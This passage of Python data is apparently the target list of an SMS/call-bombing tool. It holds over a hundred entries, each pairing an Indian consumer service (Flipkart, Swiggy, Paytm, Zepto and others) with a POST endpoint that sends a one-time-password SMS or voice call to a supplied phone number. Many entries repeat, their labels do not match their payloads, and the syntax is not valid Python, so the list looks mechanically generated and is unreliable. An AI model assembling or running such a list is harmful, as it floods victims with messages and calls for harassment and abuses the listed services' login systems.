    {'name': 'Rapido WhatsApp', 'url': 'https://rapido.bike/v1/user/otplogin', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobileNumber":"{phone}"}}},
    {'name': 'Pharmeasy WhatsApp', 'url': 'https://pharmeasy.in/api/v2/login/sendotp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobile":"{phone}"}}},
    {'name': 'Phonepe Call', 'url': 'https://phonepe.com/api/v2/login/sendotp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phoneNumber":"{phone}","otpType":"voice"}}},
    {'name': 'Pharmeasy WhatsApp', 'url': 'https://pharmeasy.in/api/v2/login/sendotp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"number":"{phone}","otpOnCall":true}}},
    {'name': 'Gokwik WhatsApp', 'url': 'https://gokwik.co/api/v2/otpgenerate', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobile":"{phone}"}}},
    {'name': 'Pokerbaazi Call', 'url': 'https://pokerbaazi.com/gw/login-register/v1/sendOTP', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"number":"{phone}","otpOnCall":true}}},
    {'name': 'Swiggy WhatsApp', 'url': 'https://swiggy.com/v3/auth/otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phone":"{phone}","countryCode":"91"}}},
    {'name': 'Oyorooms WhatsApp', 'url': 'https://oyorooms.com/api/v1/customers/sendOtp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobile":"{phone}"}}},
    {'name': 'Rapido WhatsApp', 'url': 'https://rapido.bike/gw/login-register/v1/sendOTP', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phone":"{phone}","countryCode":"91"}}},
    {'name': 'Myntra Call', 'url': 'https://myntra.com/api/v2/otpgenerate', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phone":"{phone}","countryCode":"91"}}},
    {'name': 'Myntra SMS', 'url': 'https://myntra.com/api/v3/user/otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phoneNumber":"{phone}","otpType":"voice"}}},
    {'name': 'Dmart Call', 'url': 'https://dmart.ready.in/v3/auth/otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobile":"{phone}"}}},
    {'name': 'Wakefit WhatsApp', 'url': 'https://wakefit.co/v3/auth/otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phoneNumber":"{phone}","otpType":"voice"}}},
    {'name': 'Pharmeasy SMS', 'url': 'https://pharmeasy.in/api/v2/login/sendotp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"number":"{phone}","otpOnCall":true}}},
    {'name': 'Newme Call', 'url': 'https://newme.asia/api/v2/login/sendotp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobile":"{phone}"}}},
    {'name': 'Doubtnut WhatsApp', 'url': 'https://doubtnut.com/v1/user/otplogin', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phoneNumber":"{phone}","otpType":"voice"}}},
    {'name': 'Myntra SMS', 'url': 'https://myntra.com/gw/login-register/v1/sendOTP', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobileNumber":"{phone}"}}},
    {'name': 'Phonepe SMS', 'url': 'https://phonepe.com/api/v2/otpgenerate', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobileNumber":"{phone}"}}},
    {'name': 'Newme WhatsApp', 'url': 'https://newme.asia/api/v1/customers/sendOtp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobileNumber":"{phone}"}}},
    {'name': 'Cred WhatsApp', 'url': 'https://cred.club/v3/auth/otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"number":"{phone}","otpOnCall":true}}},
    {'name': 'Instamart Call', 'url': 'https://instamart.com/api/v2/otpgenerate', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobile":"{phone}"}}},
    {'name': 'Pokerbaazi Call', 'url': 'https://pokerbaazi.com/v1/user/otplogin', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phoneNumber":"{phone}","otpType":"voice"}}},
    {'name': 'Blinkit SMS', 'url': 'https://blinkit.com/api/v2/otpgenerate', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobileNumber":"{phone}"}}},
    {'name': 'Bigbasket Call', 'url': 'https://bigbasket.com/api/v1/auth/otpsend', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phone":"{phone}","countryCode":"91"}}},
    {'name': 'Blinkit WhatsApp', 'url': 'https://blinkit.com/api/v1/auth/otpsend', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phone":"{phone}","countryCode":"91"}}},
    {'name': 'Wakefit SMS', 'url': 'https://wakefit.co/api/v2/otpgenerate', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phoneNumber":"{phone}","otpType":"voice"}}},
    {'name': 'Flipkart WhatsApp', 'url': 'https://flipkart.com/api/v3/user/otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phoneNumber":"{phone}","otpType":"voice"}}},
    {'name': 'Phonepe WhatsApp', 'url': 'https://phonepe.com/api/v1/customers/sendOtp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"number":"{phone}","otpOnCall":true}}},
    {'name': 'Zivame WhatsApp', 'url': 'https://zivame.com/v3/auth/otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobileNumber":"{phone}"}}},
    {'name': 'Zepto SMS', 'url': 'https://zepto.com/v1/user/otplogin', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobile":"{phone}"}}},
    {'name': 'Newme SMS', 'url': 'https://newme.asia/v3/auth/otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobile":"{phone}"}}},
    {'name': 'Zepto WhatsApp', 'url': 'https://zepto.com/api/v2/login/sendotp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobileNumber":"{phone}"}}},
    {'name': 'Myntra Call', 'url': 'https://myntra.com/v3/auth/otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"number":"{phone}","otpOnCall":true}}},
    {'name': 'Tatacapital SMS', 'url': 'https://tatacapital.com/api/v2/auth/send-otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobile":"{phone}"}}},
    {'name': 'Pharmeasy Call', 'url': 'https://pharmeasy.in/api/v3/user/otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"number":"{phone}","otpOnCall":true}}},
    {'name': 'Newme Call', 'url': 'https://newme.asia/api/v3/user/otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"number":"{phone}","otpOnCall":true}}},
    {'name': 'Shiprocket SMS', 'url': 'https://shiprocket.in/api/v2/login/sendotp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phoneNumber":"{phone}","otpType":"voice"}}},
    {'name': 'Nykaa WhatsApp', 'url': 'https://nykaa.com/api/v3/user/otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phone":"{phone}","countryCode":"91"}}},
    {'name': 'Makemytrip Call', 'url': 'https://makemytrip.com/v3/auth/otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"number":"{phone}","otpOnCall":true}}},
    {'name': 'Flipkart Call', 'url': 'https://flipkart.com/api/v1/customers/sendOtp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"number":"{phone}","otpOnCall":true}}},
    {'name': 'Uber SMS', 'url': 'https://uber.com/gw/login-register/v1/sendOTP', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobileNumber":"{phone}"}}},
    {'name': 'Uber SMS', 'url': 'https://uber.com/api/v2/otpgenerate', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"number":"{phone}","otpOnCall":true}}},
    {'name': 'Api-Gateway SMS', 'url': 'https://api-gateway.juno.lenskart.com/api/v2/login/sendotp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobileNumber":"{phone}"}}},
    {'name': 'Zepto SMS', 'url': 'https://zepto.com/api/v3/user/otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"number":"{phone}","otpOnCall":true}}},
    {'name': 'Khatabook WhatsApp', 'url': 'https://khatabook.com/api/v2/login/sendotp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"number":"{phone}","otpOnCall":true}}},
    {'name': 'Flipkart WhatsApp', 'url': 'https://flipkart.com/api/v1/auth/otpsend', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"number":"{phone}","otpOnCall":true}}},
    {'name': 'Blinkit WhatsApp', 'url': 'https://blinkit.com/api/v3/user/otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phoneNumber":"{phone}","otpType":"voice"}}},
    {'name': 'Ajio SMS', 'url': 'https://ajio.com/api/v2/login/sendotp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"number":"{phone}","otpOnCall":true}}},
    {'name': 'Instamart SMS', 'url': 'https://instamart.com/v1/user/otplogin', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"number":"{phone}","otpOnCall":true}}},
    {'name': 'Zivame Call', 'url': 'https://zivame.com/api/v1/auth/otpsend', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"number":"{phone}","otpOnCall":true}}},
    {'name': 'Cred SMS', 'url': 'https://cred.club/api/v2/otpgenerate', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phone":"{phone}","countryCode":"91"}}},
    {'name': 'Amazon Call', 'url': 'https://amazon.in/v3/auth/otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobileNumber":"{phone}"}}},
    {'name': 'Bigbasket Call', 'url': 'https://bigbasket.com/api/v1/auth/otpsend', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobileNumber":"{phone}"}}},
    {'name': 'Cred Call', 'url': 'https://cred.club/api/v2/auth/send-otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phone":"{phone}","countryCode":"91"}}},
    {'name': 'Wakefit Call', 'url': 'https://wakefit.co/api/v2/otpgenerate', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phoneNumber":"{phone}","otpType":"voice"}}},
    {'name': '1Mg WhatsApp', 'url': 'https://1mg.com/v3/auth/otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobileNumber":"{phone}"}}},
    {'name': 'Wakefit Call', 'url': 'https://wakefit.co/v1/user/otplogin', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobile":"{phone}"}}},
    {'name': 'Goibibo Call', 'url': 'https://goibibo.com/api/v1/customers/sendOtp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobile":"{phone}"}}},
    {'name': 'Jupiter Call', 'url': 'https://jupiter.money/api/v2/otpgenerate', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phoneNumber":"{phone}","otpType":"voice"}}},
    {'name': 'Nykaa SMS', 'url': 'https://nykaa.com/api/v2/otpgenerate', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phoneNumber":"{phone}","otpType":"voice"}}},
    {'name': 'Bigbasket WhatsApp', 'url': 'https://bigbasket.com/v1/user/otplogin', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobile":"{phone}"}}},
    {'name': 'Oyorooms SMS', 'url': 'https://oyorooms.com/api/v1/auth/otpsend', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phoneNumber":"{phone}","otpType":"voice"}}},
    {'name': 'Myntra Call', 'url': 'https://myntra.com/v3/auth/otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phone":"{phone}","countryCode":"91"}}},
    {'name': 'Flipkart WhatsApp', 'url': 'https://flipkart.com/api/v2/login/sendotp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"number":"{phone}","otpOnCall":true}}},
    {'name': 'Pharmeasy Call', 'url': 'https://pharmeasy.in/api/v2/otpgenerate', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phoneNumber":"{phone}","otpType":"voice"}}},
    {'name': 'Olacabs SMS', 'url': 'https://olacabs.com/v1/user/otplogin', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phone":"{phone}","countryCode":"91"}}},
    {'name': 'Swiggy SMS', 'url': 'https://swiggy.com/api/v2/otpgenerate', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phoneNumber":"{phone}","otpType":"voice"}}},
    {'name': 'Zepto WhatsApp', 'url': 'https://zepto.com/api/v2/auth/send-otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobile":"{phone}"}}},
    {'name': 'Paytm SMS', 'url': 'https://paytm.com/v3/auth/otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobileNumber":"{phone}"}}},
    {'name': 'Wakefit WhatsApp', 'url': 'https://wakefit.co/api/v2/login/sendotp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phoneNumber":"{phone}","otpType":"voice"}}},
    {'name': 'Makemytrip WhatsApp', 'url': 'https://makemytrip.com/api/v2/auth/send-otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"number":"{phone}","otpOnCall":true}}},
    {'name': 'Zepto WhatsApp', 'url': 'https://zepto.com/api/v3/user/otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phone":"{phone}","countryCode":"91"}}},
    {'name': 'Makemytrip WhatsApp', 'url': 'https://makemytrip.com/api/v2/auth/send-otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobileNumber":"{phone}"}}},
    {'name': 'Amazon WhatsApp', 'url': 'https://amazon.in/api/v3/user/otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phoneNumber":"{phone}","otpType":"voice"}}},
    {'name': 'Ajio SMS', 'url': 'https://ajio.com/api/v1/auth/otpsend', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobile":"{phone}"}}},
    {'name': 'Jupiter Call', 'url': 'https://jupiter.money/v1/user/otplogin', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"number":"{phone}","otpOnCall":true}}},
    {'name': 'Pharmeasy Call', 'url': 'https://pharmeasy.in/api/v2/login/sendotp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobile":"{phone}"}}},
    {'name': 'Swiggy SMS', 'url': 'https://swiggy.com/api/v1/auth/otpsend', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobile":"{phone}"}}},
    {'name': 'Zivame WhatsApp', 'url': 'https://zivame.com/api/v2/otpgenerate', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phone":"{phone}","countryCode":"91"}}},
    {'name': 'Flipkart WhatsApp', 'url': 'https://flipkart.com/api/v2/login/sendotp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobileNumber":"{phone}"}}},
    {'name': 'Shiprocket SMS', 'url': 'https://shiprocket.in/api/v2/otpgenerate', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"number":"{phone}","otpOnCall":true}}},
    {'name': 'Goibibo Call', 'url': 'https://goibibo.com/api/v2/otpgenerate', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phone":"{phone}","countryCode":"91"}}},
    {'name': 'Nykaa SMS', 'url': 'https://nykaa.com/gw/login-register/v1/sendOTP', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phone":"{phone}","countryCode":"91"}}},
    {'name': 'Ajio WhatsApp', 'url': 'https://ajio.com/api/v1/customers/sendOtp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"number":"{phone}","otpOnCall":true}}},
    {'name': 'Wakefit WhatsApp', 'url': 'https://wakefit.co/api/v2/otpgenerate', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobileNumber":"{phone}"}}},
    {'name': 'Dmart SMS', 'url': 'https://dmart.ready.in/api/v2/login/sendotp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobile":"{phone}"}}},
    {'name': 'Khatabook SMS', 'url': 'https://khatabook.com/v1/user/otplogin', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobileNumber":"{phone}"}}},
    {'name': 'Dmart SMS', 'url': 'https://dmart.ready.in/api/v1/customers/sendOtp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phoneNumber":"{phone}","otpType":"voice"}}},
    {'name': 'Meesho Call', 'url': 'https://meesho.com/v1/user/otplogin', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobileNumber":"{phone}"}}},
    {'name': 'Goibibo WhatsApp', 'url': 'https://goibibo.com/api/v2/auth/send-otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phoneNumber":"{phone}","otpType":"voice"}}},
    {'name': 'Newme WhatsApp', 'url': 'https://newme.asia/api/v1/auth/otpsend', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phone":"{phone}","countryCode":"91"}}},
    {'name': 'Flipkart SMS', 'url': 'https://flipkart.com/api/v1/auth/otpsend', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phone":"{phone}","countryCode":"91"}}},
    {'name': '1Mg Call', 'url': 'https://1mg.com/gw/login-register/v1/sendOTP', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phone":"{phone}","countryCode":"91"}}},
    {'name': 'Bigbasket SMS', 'url': 'https://bigbasket.com/gw/login-register/v1/sendOTP', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phone":"{phone}","countryCode":"91"}}},
    {'name': 'Zepto SMS', 'url': 'https://zepto.com/api/v1/customers/sendOtp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobileNumber":"{phone}"}}},
    {'name': 'Zepto SMS', 'url': 'https://zepto.com/api/v1/customers/sendOtp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phoneNumber":"{phone}","otpType":"voice"}}},
    {'name': 'Flipkart SMS', 'url': 'https://flipkart.com/gw/login-register/v1/sendOTP', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phone":"{phone}","countryCode":"91"}}},
    {'name': 'Pharmeasy WhatsApp', 'url': 'https://pharmeasy.in/api/v1/customers/sendOtp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobile":"{phone}"}}},
    {'name': 'Wakefit WhatsApp', 'url': 'https://wakefit.co/v1/user/otplogin', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phone":"{phone}","countryCode":"91"}}},
    {'name': 'Pokerbaazi SMS', 'url': 'https://pokerbaazi.com/v3/auth/otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phone":"{phone}","countryCode":"91"}}},
    {'name': 'Meesho Call', 'url': 'https://meesho.com/gw/login-register/v1/sendOTP', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"number":"{phone}","otpOnCall":true}}},
    {'name': '1Mg WhatsApp', 'url': 'https://1mg.com/api/v2/login/sendotp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"number":"{phone}","otpOnCall":true}}},
    {'name': '1Mg WhatsApp', 'url': 'https://1mg.com/api/v1/auth/otpsend', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"number":"{phone}","otpOnCall":true}}},
    {'name': 'Tatacapital Call', 'url': 'https://tatacapital.com/api/v2/login/sendotp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phoneNumber":"{phone}","otpType":"voice"}}},
    {'name': 'Pharmeasy Call', 'url': 'https://pharmeasy.in/api/v3/user/otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"number":"{phone}","otpOnCall":true}}},
    {'name': 'Blinkit SMS', 'url': 'https://blinkit.com/api/v1/auth/otpsend', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobileNumber":"{phone}"}}},
    {'name': 'Swiggy WhatsApp', 'url': 'https://swiggy.com/v1/user/otplogin', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobileNumber":"{phone}"}}},
    {'name': 'Makemytrip SMS', 'url': 'https://makemytrip.com/v1/user/otplogin', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobile":"{phone}"}}},
    {'name': 'Jupiter WhatsApp', 'url': 'https://jupiter.money/api/v1/customers/sendOtp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobileNumber":"{phone}"}}},
    {'name': 'Jupiter WhatsApp', 'url': 'https://jupiter.money/v1/user/otplogin', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phoneNumber":"{phone}","otpType":"voice"}}},
    {'name': 'Zivame SMS', 'url': 'https://zivame.com/v3/auth/otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phone":"{phone}","countryCode":"91"}}},
    {'name': 'Uber Call', 'url': 'https://uber.com/api/v2/otpgenerate', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phone":"{phone}","countryCode":"91"}}},
    {'name': 'Dmart WhatsApp', 'url': 'https://dmart.ready.in/gw/login-register/v1/sendOTP', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phone":"{phone}","countryCode":"91"}}},
    {'name': 'Olacabs WhatsApp', 'url': 'https://olacabs.com/api/v3/user/otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"number":"{phone}","otpOnCall":true}}},
    {'name': 'Paytm Call', 'url': 'https://paytm.com/api/v1/customers/sendOtp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobileNumber":"{phone}"}}},
    {'name': 'Goibibo WhatsApp', 'url': 'https://goibibo.com/api/v1/customers/sendOtp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobile":"{phone}"}}},
    {'name': 'Oyorooms WhatsApp', 'url': 'https://oyorooms.com/api/v2/otpgenerate', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobileNumber":"{phone}"}}},
    {'name': 'Zivame Call', 'url': 'https://zivame.com/api/v1/auth/otpsend', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"number":"{phone}","otpOnCall":true}}},
    {'name': 'Pokerbaazi SMS', 'url': 'https://pokerbaazi.com/api/v1/customers/sendOtp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phone":"{phone}","countryCode":"91"}}},
    {'name': 'Zomato SMS', 'url': 'https://zomato.com/api/v1/customers/sendOtp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phone":"{phone}","countryCode":"91"}}},
    {'name': 'Blinkit WhatsApp', 'url': 'https://blinkit.com/api/v1/customers/sendOtp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phoneNumber":"{phone}","otpType":"voice"}}},
    {'name': 'Zivame Call', 'url': 'https://zivame.com/api/v1/auth/otpsend', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phone":"{phone}","countryCode":"91"}}},
    {'name': 'Shiprocket WhatsApp', 'url': 'https://shiprocket.in/api/v2/auth/send-otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobileNumber":"{phone}"}}},
    {'name': 'Olacabs WhatsApp', 'url': 'https://olacabs.com/api/v2/login/sendotp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phone":"{phone}","countryCode":"91"}}},
    {'name': 'Dmart SMS', 'url': 'https://dmart.ready.in/v1/user/otplogin', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phone":"{phone}","countryCode":"91"}}},
    {'name': 'Zepto SMS', 'url': 'https://zepto.com/v1/user/otplogin', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobile":"{phone}"}}},
    {'name': 'Rapido SMS', 'url': 'https://rapido.bike/v1/user/otplogin', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobileNumber":"{phone}"}}},
    {'name': 'Shiprocket Call', 'url': 'https://shiprocket.in/gw/login-register/v1/sendOTP', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobileNumber":"{phone}"}}},
    {'name': '1Mg Call', 'url': 'https://1mg.com/api/v2/login/sendotp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobile":"{phone}"}}},
    {'name': 'Nykaa SMS', 'url': 'https://nykaa.com/v3/auth/otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phoneNumber":"{phone}","otpType":"voice"}}},
    {'name': 'Phonepe SMS', 'url': 'https://phonepe.com/api/v2/otpgenerate', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobile":"{phone}"}}},
    {'name': 'Pharmeasy WhatsApp', 'url': 'https://pharmeasy.in/api/v3/user/otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phoneNumber":"{phone}","otpType":"voice"}}},
    {'name': 'Olacabs WhatsApp', 'url': 'https://olacabs.com/api/v2/auth/send-otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobileNumber":"{phone}"}}},
    {'name': 'Shiprocket Call', 'url': 'https://shiprocket.in/api/v3/user/otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phone":"{phone}","countryCode":"91"}}},
    {'name': 'Goibibo WhatsApp', 'url': 'https://goibibo.com/api/v2/auth/send-otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"number":"{phone}","otpOnCall":true}}},
    {'name': 'Amazon Call', 'url': 'https://amazon.in/api/v1/auth/otpsend', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phone":"{phone}","countryCode":"91"}}},
    {'name': 'Cred Call', 'url': 'https://cred.club/v3/auth/otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobileNumber":"{phone}"}}},
    {'name': '1Mg SMS', 'url': 'https://1mg.com/api/v3/user/otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phone":"{phone}","countryCode":"91"}}},
    {'name': 'Dmart WhatsApp', 'url': 'https://dmart.ready.in/api/v2/auth/send-otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"number":"{phone}","otpOnCall":true}}},
    {'name': 'Myntra SMS', 'url': 'https://myntra.com/v1/user/otplogin', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"number":"{phone}","otpOnCall":true}}},
    {'name': 'Bigbasket Call', 'url': 'https://bigbasket.com/v1/user/otplogin', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobileNumber":"{phone}"}}},
